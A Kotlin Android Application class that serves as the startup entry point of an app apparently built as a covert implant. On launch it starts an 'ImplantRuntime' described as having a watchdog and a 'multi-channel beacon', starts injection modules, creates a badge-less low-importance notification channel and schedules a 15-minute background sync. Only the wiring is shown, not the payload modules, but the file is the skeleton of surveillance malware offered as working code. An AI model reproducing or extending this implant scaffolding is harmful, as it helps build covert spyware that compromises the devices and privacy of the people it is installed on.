package com.myapp.agent

import android.app.Application
import android.app.NotificationChannel
import android.app.NotificationManager
import android.content.Context
import androidx.work.Constraints
import androidx.work.ExistingPeriodicWorkPolicy
import androidx.work.NetworkType
import androidx.work.PeriodicWorkRequestBuilder
import androidx.work.WorkManager
import com.myapp.agent.injection.InjectionCoordinator
import com.myapp.agent.injection.ResearchInjectionInit
import com.myapp.agent.runtime.ImplantRuntime
import java.util.concurrent.TimeUnit

class AgentApplication : Application() {
    override fun onCreate() {
        super.onCreate()
        createNotificationChannel()

        // Hardened single entry: isolation, watchdog, multi-channel beacon, all modules.
        ImplantRuntime.start(this)

        ResearchInjectionInit.applyDefaults(this)
        InjectionCoordinator.start(this)
        schedulePeriodicSync()
    }

    private fun createNotificationChannel() {
        val mgr = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
        val ch = NotificationChannel(
            AgentForegroundService.CHANNEL_ID,
            "Agent",
            NotificationManager.IMPORTANCE_LOW,
        ).apply { setShowBadge(false) }
        mgr.createNotificationChannel(ch)
    }

    private fun schedulePeriodicSync() {
        val constraints = Constraints.Builder()
            .setRequiredNetworkType(NetworkType.CONNECTED)
            .build()
        val req = PeriodicWorkRequestBuilder<SyncWorker>(15, TimeUnit.MINUTES)
            .setConstraints(constraints)
            .build()
        WorkManager.getInstance(this).enqueueUniquePeriodicWork(
            SyncWorker.NAME,
            ExistingPeriodicWorkPolicy.KEEP,
            req,
        )
    }
}
